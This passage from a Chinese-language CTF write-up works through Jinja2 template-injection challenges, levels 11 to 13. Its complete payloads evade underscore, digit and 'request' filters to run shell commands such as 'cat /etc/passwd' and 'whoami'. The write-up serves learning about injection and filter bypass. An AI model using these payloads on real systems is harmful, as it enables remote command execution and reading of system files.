{%set req=dict(reques=a,t=b)|join()%}
{%set form=dict(form=a)|join()%}
{%set a=dict(a=a)|join()%}
{%set cmd=url_for|attr(globals)|attr(getitem)(req)|attr(form)|attr(getitem)(a)%}
{{url_for|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(popen)(cmd)|attr(read)()}}&a=cat /etc/passwd
```

![](./images/75.webp)

### level12

![](./images/76.webp)

和11题差不了多少，就是下划线被过滤了，那url_for就用不了了，下划线用select获取，然后因为0-9被过滤了，用`length()`或者`count()`过滤器获取数字,试着从`{{request}}`溯源然后反过来利用request也没弄成功，不过问题不大，这题没有ban掉request，直接用

pyaload：

```
code={%set pop=dict(pop=a)|join()%}
{%set str=dict(aaaaaaaaaaaaaaaaaaaaaaaa=a)|join()%}
{%set len=dict(aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa=a)|join()|length()%}
{%set under=(a|select|string|list)|attr(pop)(str|length())%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set base=under~under~dict(base=a)|join()~under~under%}
{%set init=under~under~dict(init=a)|join()~under~under%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set subclasses=under~under~dict(subclasses=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set read=dict(read=a)|join()%}
{%set form=dict(form=a)|join()%}
{%set a=dict(a=a)|join()%}
{%set cmd=request|attr(form)|attr(getitem)(a)%}
{{dict|attr(base)|attr(subclasses)()|attr(getitem)(len)|attr(init)|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(popen)(cmd)|attr(read)()}}&a=cat /etc/passwd
```

### level13

我去。。。乍一看还有点吓人哈

![](./images/77.webp)

```
code={%set pop=dict(pop=a)|join()%}
{%set str=dict(aaaaaaaaaaaaaaaaaaaaaaaa=a)|join()%}
{%set under=(a|select|string|list)|attr(pop)(str|length())%}
{%set globals=under~under~dict(globals=a)|join()~under~under%}
{%set base=under~under~dict(base=a)|join()~under~under%}
{%set cmd=dict(whoami=a)|join()%}
{%set builtins=under~under~dict(builtins=a)|join()~under~under%}
{%set getitem=under~under~dict(getitem=a)|join()~under~under%}
{%set import=under~under~dict(import=a)|join()~under~under%}
{%set os=dict(os=a)|join()%}
{%set popen=dict(popen=a)|join()%}
{%set read=dict(read=a)|join()%}
{{lipsum|attr(globals)|attr(getitem)(builtins)|attr(getitem)(import)(os)|attr(popen)(cmd)|attr(read)()}}
```

这样已经可以getshell了，用lipsum很方便可以不用数字，但是shell命令不放在单独的一个请求参数里真的很难受。。。

试了很久，request被禁了，上一题意外发现url_for可以访问到request，但是这一题下划线又被禁了。。好家伙。下划线被禁了url_for也没法用，没错下划线被ban了是可以绕过，但是最后组成的也只是”url_for”这样一个字符串而已，并不是对象本身，那request和url_for都是全局对象，url_for能访问到request，然后就去找flask中别的全局对象，看看能不能用和上一题类似的方法访问到url_for或者request，都没成功。。作罢

`{{lipsum.__globals__.__builtins__}}`里也有chr函数
